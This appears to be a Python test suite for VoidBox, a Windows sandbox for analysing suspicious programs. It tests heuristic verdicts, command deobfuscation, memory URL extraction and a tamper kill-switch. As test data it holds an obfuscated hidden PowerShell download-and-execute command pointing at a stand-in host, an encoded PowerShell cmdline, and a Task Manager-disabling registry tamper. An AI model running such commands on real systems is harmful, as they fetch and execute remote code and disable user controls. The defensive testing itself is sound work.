"""Comprehensive unit and end-to-end tests for VoidBox."""

from __future__ import annotations

import base64
import ctypes
import json
import os
import shutil
import sys
import tempfile
import time
import unittest
import xml.etree.ElementTree as ET
from pathlib import Path

from voidbox.core import paths, win32_native
from voidbox.core.controller import AnalysisController
from voidbox.core.event_bus import EventBus
from voidbox.core.heuristics import RULES_CATALOG, HeuristicEngine
from voidbox.core.models import (
    EventCategory,
    Severity,
    TamperAction,
    TargetConfig,
    TargetMode,
    VerdictStatus,
)
from voidbox.core.target_launcher import (
    build_target_metadata,
    deobfuscate_winr_command,
    inspect_pe_metadata,
)
from voidbox.core.wsb_generator import WsbConfig, generate_wsb_xml


def _has_graphic_emoji(text: str) -> bool:
    for ch in text:
        code = ord(ch)
        if 0x1F300 <= code <= 0x1FAFF or 0x2600 <= code <= 0x27BF:
            return True
    return False


class VoidBoxTestSuite(unittest.TestCase):
    def setUp(self) -> None:
        self._temp_dir = tempfile.TemporaryDirectory(prefix="voidbox_test_")
        self.tmp_path = Path(self._temp_dir.name)
        self._cleanup_session_ids: list[str] = []

    def tearDown(self) -> None:
        cleanup_roots = (
            Path.home() / "Downloads" / "VoidBox_Reports",
            Path(r"C:\SandboxShare\Reports"),
        )
        for sid in self._cleanup_session_ids:
            if sid:
                for root in cleanup_roots:
                    cand = root / sid
                    if cand.exists():
                        shutil.rmtree(cand, ignore_errors=True)
        self._temp_dir.cleanup()

    def test_win32_mbi_64bit_size(self) -> None:
        if ctypes.sizeof(ctypes.c_void_p) == 8:
            self.assertEqual(ctypes.sizeof(win32_native.MEMORY_BASIC_INFORMATION), 48)
        else:
            self.assertGreater(ctypes.sizeof(win32_native.MEMORY_BASIC_INFORMATION), 0)

    def test_paths_dev_resolution(self) -> None:
        self.assertFalse(paths.is_frozen())
        self.assertTrue(paths.get_app_dir().is_dir())
        writable = paths.get_writable_data_dir()
        self.assertTrue(writable.is_dir())
        self.assertIn(os.getpid(), paths.get_own_process_pids())
        self.assertTrue(paths.get_own_process_name().endswith(".exe"))

    def test_winr_deobfuscator_caret_and_base64(self) -> None:
        ps_inner = "Invoke-Expression (New-Object Net.WebClient).DownloadString('https://evil-test.invalid/payload.ps1')"
        b64_payload = base64.b64encode(ps_inner.encode("utf-16-le")).decode("ascii")
        raw_cmd = f"cmd /c p^o^w^e^r^s^h^e^l^l -NoP -W Hidden -enc {b64_payload}"

        res = deobfuscate_winr_command(raw_cmd)
        self.assertTrue(res["is_obfuscated"])
        self.assertIn("powershell", res["lolbins"])
        self.assertIn("cmd", res["lolbins"])
        self.assertIn("https://evil-test.invalid/payload.ps1", res["urls"])
        self.assertTrue(any("DownloadString" in item for item in res["decoded_b64"]))

    def test_pe_metadata_parser_no_long_hashes(self) -> None:
        pe = inspect_pe_metadata(sys.executable)
        self.assertTrue(pe.get("is_pe"))
        self.assertIn(pe.get("machine"), ("x86", "x64", "ARM64"))
        self.assertGreater(pe.get("number_of_sections", 0), 0)

        meta = build_target_metadata(TargetConfig(mode=TargetMode.FILE, file_path=sys.executable))
        meta_json = json.dumps(meta.to_dict()).lower()
        for forbidden in ("sha256", "sha1", "md5", "sha512"):
            self.assertNotIn(forbidden, meta_json)

    def test_heuristic_live_progression_and_catalog(self) -> None:
        tiers = {r.verdict_tier for r in RULES_CATALOG}
        self.assertEqual(tiers, {VerdictStatus.GOOD, VerdictStatus.SUSPICIOUS, VerdictStatus.DANGEROUS})

        bus = EventBus()
        engine = HeuristicEngine(bus)
        engine.set_initial_running_good(0.0)
        self.assertEqual(engine.get_status(), VerdictStatus.GOOD)

        # Benign local process & loopback socket keep GOOD
        ev_benign = bus.emit(
            EventCategory.NETWORK,
            Severity.GOOD,
            "NET_CONNECT",
            "Loopback connection",
            pid=1001,
            target="127.0.0.1:8080",
            details={"remote_ip": "127.0.0.1", "remote_port": 8080},
        )
        engine.evaluate_event(ev_benign)
        self.assertEqual(engine.get_status(), VerdictStatus.GOOD)

        # Escalate to SUSPICIOUS
        ev_shell = bus.emit(
            EventCategory.PROCESS,
            Severity.MEDIUM,
            "PROCESS_SPAWN",
            "Spawned cmd.exe",
            pid=1002,
            process_name="cmd.exe",
            details={"cmdline": "cmd.exe /c echo hi"},
        )
        engine.evaluate_event(ev_shell)
        ev_raw_ip = bus.emit(
            EventCategory.NETWORK,
            Severity.HIGH,
            "NET_CONNECT",
            "Raw IP outbound",
            pid=1002,
            target="198.51.100.77:4444",
            details={"remote_ip": "198.51.100.77", "remote_port": 4444},
        )
        engine.evaluate_event(ev_raw_ip)
        self.assertEqual(engine.get_status(), VerdictStatus.SUSPICIOUS)

        # Escalate to DANGEROUS
        ev_ps = bus.emit(
            EventCategory.PROCESS,
            Severity.HIGH,
            "PROCESS_SPAWN",
            "Hidden encoded powershell",
            pid=1003,
            process_name="powershell.exe",
            details={"cmdline": "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAKAApAA=="},
        )
        engine.evaluate_event(ev_ps)
        self.assertEqual(engine.get_status(), VerdictStatus.DANGEROUS)

        statuses = [tr.to_status for tr in engine.get_transitions()]
        self.assertEqual(
            statuses,
            [VerdictStatus.GOOD, VerdictStatus.SUSPICIOUS, VerdictStatus.DANGEROUS],
        )

    def test_end_to_end_headless_session_mock_script(self) -> None:
        sample_dir = self.tmp_path / "sample_work"
        export_dir = self.tmp_path / "exports"
        sample_dir.mkdir(parents=True, exist_ok=True)
        export_dir.mkdir(parents=True, exist_ok=True)

        sample_script = sample_dir / "benign_probe.py"
        marker_file = sample_dir / "dropped_note.txt"
        sample_script.write_text(
            (
                "import os, subprocess, time\n"
                "from pathlib import Path\n"
                "marker_url = 'http://voidbox-test-marker.invalid/' + 'beacon'\n"
                "marker_bytes = marker_url.encode('utf-8')\n"
                "child = subprocess.Popen(['cmd', '/k', 'echo voidbox_child'], stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=0x08000000)\n"
                "time.sleep(0.4)\n"
                "(Path(__file__).resolve().parent / 'dropped_note.txt').write_text('hello_voidbox', encoding='utf-8')\n"
                "time.sleep(3.0)\n"
            ),
            encoding="utf-8",
        )

        controller = AnalysisController()
        cfg = TargetConfig(
            mode=TargetMode.FILE,
            file_path=str(sample_script),
            working_dir=str(sample_dir),
            timeout_seconds=10,
            self_protect_enabled=True,
            auto_dump_on_stop=True,
            custom_export_dir=str(export_dir),
        )
        ok, msg = controller.start_session(cfg)
        self.assertTrue(ok, msg)

        snap = controller.get_session_snapshot()
        self._cleanup_session_ids.append(snap["session_id"])

        try:
            # Wait deterministically until script allocates marker_url, spawns cmd, and drops file
            ready_deadline = time.time() + 6.0
            while time.time() < ready_deadline and not marker_file.is_file():
                time.sleep(0.1)
            self.assertTrue(marker_file.is_file(), "Mock script did not finish setup within 6s")

            dumps = controller.dump_memory_now()
            all_urls = [u for d in dumps for u in d.urls]
            self.assertIn("http://voidbox-test-marker.invalid/beacon", all_urls)
        finally:
            summary = controller.stop_session(terminate_target=True, reason="Test complete")

        proc_names = {p.name.lower() for p in summary.processes}
        self.assertTrue(any("python" in name for name in proc_names), proc_names)
        self.assertIn("cmd.exe", proc_names)

        # File creation detected either by FileMonitor or SystemDiff
        diff_created = summary.system_diff.created_files if summary.system_diff else []
        file_events = [
            ev.target.lower()
            for ev in summary.events
            if ev.category == EventCategory.FILE
        ]
        self.assertTrue(
            any("dropped_note.txt" in p.lower() for p in diff_created)
            or any("dropped_note.txt" in p for p in file_events),
            "Expected dropped_note.txt in FileMonitor or SystemDiff",
        )

        md_files = [Path(p) for p in summary.export_paths if p.endswith("AI_Analysis_Report.md")]
        json_files = [Path(p) for p in summary.export_paths if p.endswith("report.json")]
        self.assertTrue(md_files and md_files[0].is_file())
        self.assertTrue(json_files and json_files[0].is_file())

        md_text = md_files[0].read_text(encoding="utf-8")
        self.assertFalse(_has_graphic_emoji(md_text), "Exported report must not contain graphic emojis")
        self.assertNotIn("sha256", md_text.lower())
        self.assertNotIn("md5", md_text.lower())

    def test_self_protect_kill_switch_synthetic_tamper(self) -> None:
        sample_dir = self.tmp_path / "tamper_work"
        export_dir = self.tmp_path / "tamper_exports"
        sample_dir.mkdir(parents=True, exist_ok=True)
        export_dir.mkdir(parents=True, exist_ok=True)

        sleeper = sample_dir / "sleeper_target.py"
        sleeper.write_text(
            "import time\nsecret_marker = 'http://tamper-ram-marker.invalid/drop'\ntime.sleep(30)\n",
            encoding="utf-8",
        )

        controller = AnalysisController()
        cfg = TargetConfig(
            mode=TargetMode.FILE,
            file_path=str(sleeper),
            working_dir=str(sample_dir),
            timeout_seconds=15,
            self_protect_enabled=True,
            tamper_action=TamperAction.FREEZE_DUMP_KILL,
            custom_export_dir=str(export_dir),
        )
        ok, msg = controller.start_session(cfg)
        self.assertTrue(ok, msg)

        snap = controller.get_session_snapshot()
        self._cleanup_session_ids.append(snap["session_id"])
        time.sleep(0.4)

        # Inject synthetic tamper event without touching real Windows Registry
        controller.event_bus.emit(
            EventCategory.REGISTRY,
            Severity.CRITICAL,
            "REG_SET",
            "Synthetic DisableTaskMgr=1 tamper test",
            pid=999999,
            target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\DisableTaskMgr",
            details={"tamper_policy": "DisableTaskMgr", "value_name": "DisableTaskMgr", "new_value": "1"},
        )

        deadline = time.time() + 10.0
        triggered = False
        while time.time() < deadline:
            cur = controller.get_session_snapshot()
            if cur["kill_switch"].triggered and not cur["running"]:
                triggered = True
                break
            time.sleep(0.1)

        summary = controller.stop_session(terminate_target=True, reason="Test cleanup")
        self.assertTrue(triggered, "Kill-Switch did not trigger & terminate within 10s")
        self.assertTrue(summary.kill_switch.triggered)
        self.assertIn("DisableTaskMgr", summary.kill_switch.reason)
        self.assertEqual(summary.final_verdict, VerdictStatus.KILLED)

        md_files = [Path(p) for p in summary.export_paths if p.endswith("AI_Analysis_Report.md")]
        self.assertTrue(md_files and md_files[0].is_file())
        md_text = md_files[0].read_text(encoding="utf-8")
        self.assertIn("[KILLED]", md_text)
        self.assertIn("DisableTaskMgr", md_text)

    def test_wsb_xml_generation(self) -> None:
        # Standalone exe mode (2 mapped folders)
        xml_standalone = generate_wsb_xml(
            WsbConfig(
                host_share_dir=r"C:\SandboxShare",
                voidbox_dir=r"C:\Fake\dist",
                standalone_exe_mode=True,
                auto_launch=True,
            )
        )
        root_sa = ET.fromstring(xml_standalone)
        self.assertEqual(root_sa.tag, "Configuration")
        folders_sa = root_sa.findall("./MappedFolders/MappedFolder")
        self.assertEqual(len(folders_sa), 2)
        by_host_sa = {f.findtext("HostFolder"): f for f in folders_sa}
        self.assertEqual(by_host_sa[r"C:\SandboxShare"].findtext("ReadOnly"), "false")
        self.assertEqual(by_host_sa[r"C:\Fake\dist"].findtext("ReadOnly"), "true")
        self.assertIn("run_in_sandbox.bat", root_sa.findtext("./LogonCommand/Command") or "")

        # Signed-Python mode (3 mapped folders incl. C:\VoidBoxPython)
        xml_py = generate_wsb_xml(
            WsbConfig(
                host_share_dir=r"C:\SandboxShare",
                voidbox_dir=r"C:\Fake\VoidBox",
                python_dir=r"C:\Fake\Python",
                standalone_exe_mode=False,
                auto_launch=True,
            )
        )
        root_py = ET.fromstring(xml_py)
        self.assertEqual(root_py.tag, "Configuration")
        folders_py = root_py.findall("./MappedFolders/MappedFolder")
        self.assertEqual(len(folders_py), 3)
        by_host_py = {f.findtext("HostFolder"): f for f in folders_py}
        self.assertEqual(by_host_py[r"C:\SandboxShare"].findtext("ReadOnly"), "false")
        self.assertEqual(by_host_py[r"C:\Fake\VoidBox"].findtext("ReadOnly"), "true")
        self.assertEqual(by_host_py[r"C:\Fake\Python"].findtext("SandboxFolder"), r"C:\VoidBoxPython")
        self.assertEqual(by_host_py[r"C:\Fake\Python"].findtext("ReadOnly"), "true")
        self.assertIn("run_in_sandbox.bat", root_py.findtext("./LogonCommand/Command") or "")

    def test_gui_offscreen_no_copy_all_button(self) -> None:
        os.environ["QT_QPA_PLATFORM"] = "offscreen"
        from PyQt5.QtWidgets import QApplication, QPushButton

        from voidbox.gui.main_window import VoidBoxMainWindow

        app = QApplication.instance() or QApplication([])
        self.assertIsNotNone(app)
        ctrl = AnalysisController()
        win = VoidBoxMainWindow(ctrl)
        self.assertIn("VoidBox", win.windowTitle())

        buttons = [b.text().lower() for b in win.findChildren(QPushButton)]
        for forbidden in ("copy all", "copy entire", "copy log"):
            self.assertFalse(any(forbidden in txt for txt in buttons), f"Unexpected copy button: {buttons}")
        for expected_ext in ("+15s", "+30s", "+1m", "+5m"):
            self.assertIn(expected_ext, buttons)

        win.close()

    def test_benign_browser_and_firewall_noise_suppressed(self) -> None:
        bus = EventBus()
        engine = HeuristicEngine(bus)
        engine.set_initial_running_good(0.0)

        # Firewall control events must not trigger SUSP_RAW_IP_CONN
        ev_fw = bus.emit(
            EventCategory.NETWORK,
            Severity.HIGH,
            "NET_LOCKDOWN",
            "Strict outbound lockdown enabled",
            target="VoidBox_Block_Lockdown",
        )
        engine.evaluate_event(ev_fw)
        ev_preblock = bus.emit(
            EventCategory.NETWORK,
            Severity.HIGH,
            "NET_PREBLOCK_EXE",
            "Blocked outbound traffic",
            target=r"C:\Users\WDAGUtilityAccount\Desktop\sample.exe",
        )
        engine.evaluate_event(ev_preblock)

        # System Edge launched by installer should not inflate score via memory/evasion/autolaunch
        ev_edge_proc = bus.emit(
            EventCategory.PROCESS,
            Severity.INFO,
            "PROCESS_SPAWN",
            "Spawned msedge.exe",
            pid=9056,
            process_name="msedge.exe",
            details={
                "exe_path": r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
                "cmdline": r'"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" https://example.com',
            },
        )
        engine.evaluate_event(ev_edge_proc)

        ev_edge_mem = bus.emit(
            EventCategory.MEMORY,
            Severity.HIGH,
            "MEMORY_DUMP",
            "Scanned msedge.exe",
            pid=9056,
            process_name="msedge.exe",
            details={
                "suspicious_apis": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"],
                "evasion_strings": ["WDAGUtilityAccount"],
                "urls": ["https://login.live.com/oauth20_token.srf"],
            },
        )
        engine.evaluate_event(ev_edge_mem)

        ev_edge_run = bus.emit(
            EventCategory.REGISTRY,
            Severity.HIGH,
            "REG_SET",
            "MicrosoftEdgeAutoLaunch",
            target=r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_ABC123",
            details={
                "key": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_ABC123",
                "value_name": "MicrosoftEdgeAutoLaunch_ABC123",
                "value_data": r'"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window',
            },
        )
        engine.evaluate_event(ev_edge_run)

        self.assertEqual(engine.get_score(), 0)
        self.assertEqual(engine.get_status(), VerdictStatus.GOOD)

    def test_extend_timeout_live(self) -> None:
        sample_dir = self.tmp_path / "ext_work"
        export_dir = self.tmp_path / "ext_exports"
        sample_dir.mkdir(parents=True, exist_ok=True)
        export_dir.mkdir(parents=True, exist_ok=True)
        sleeper = sample_dir / "short_sleep.py"
        sleeper.write_text("import time\ntime.sleep(10)\n", encoding="utf-8")

        ctrl = AnalysisController()
        ok, msg = ctrl.start_session(
            TargetConfig(
                mode=TargetMode.FILE,
                file_path=str(sleeper),
                working_dir=str(sample_dir),
                timeout_seconds=15,
                self_protect_enabled=False,
                auto_dump_on_stop=False,
                custom_export_dir=str(export_dir),
            )
        )
        self.assertTrue(ok, msg)
        snap_before = ctrl.get_session_snapshot()
        self._cleanup_session_ids.append(snap_before["session_id"])
        rem_before = snap_before["remaining_s"]
        self.assertIsNotNone(rem_before)

        ok_ext, msg_ext = ctrl.extend_timeout(30)
        self.assertTrue(ok_ext, msg_ext)
        snap_after = ctrl.get_session_snapshot()
        self.assertGreater(snap_after["remaining_s"], rem_before + 25.0)
        ctrl.stop_session(terminate_target=True, reason="Extend timeout test cleanup")

    def test_static_anti_vm_and_silent_exit_detection(self) -> None:
        from voidbox.core.models import TargetMetadata

        bus = EventBus()
        engine = HeuristicEngine(bus)
        engine.set_initial_running_good(0.0)

        # Single benign CRT API must NOT trigger Anti-VM
        meta_clean = TargetMetadata(
            mode=TargetMode.FILE,
            display_name="normal_game.exe",
            pe_info={
                "is_pe": True,
                "has_authenticode_sig": False,
                "packed_warning": False,
                "suspicious_apis": ["IsDebuggerPresent"],
                "anti_vm_indicators": [],
            },
        )
        engine.evaluate_metadata(meta_clean)
        self.assertEqual(engine.get_score(), 0)

        # Explicit Anti-VM / Sandbox indicators MUST trigger SUSP_EVASION_SLEEP_OR_VM
        meta_evasive = TargetMetadata(
            mode=TargetMode.FILE,
            display_name="evasive_cheat.exe",
            pe_info={
                "is_pe": True,
                "has_authenticode_sig": False,
                "packed_warning": False,
                "suspicious_apis": ["IsDebuggerPresent"],
                "anti_vm_indicators": ["WDAGUtilityAccount", "VBoxService"],
            },
        )
        engine.evaluate_metadata(meta_evasive)
        hit_ids = {h.rule_id for h in engine.get_hits()}
        self.assertIn("SUSP_EVASION_SLEEP_OR_VM", hit_ids)
        self.assertGreaterEqual(engine.get_score(), 20)

        # Silent sandbox exit event also triggers SUSP_EVASION_SLEEP_OR_VM
        bus2 = EventBus()
        engine2 = HeuristicEngine(bus2)
        engine2.set_initial_running_good(0.0)
        ev_silent = bus2.emit(
            EventCategory.EVASION,
            Severity.HIGH,
            "SILENT_SANDBOX_EXIT",
            "Unsigned GUI binary exited silently in 320 ms with no activity",
            pid=4242,
            process_name="evasive_cheat.exe",
        )
        engine2.evaluate_event(ev_silent)
        self.assertIn("SUSP_EVASION_SLEEP_OR_VM", {h.rule_id for h in engine2.get_hits()})


if __name__ == "__main__":
    unittest.main()
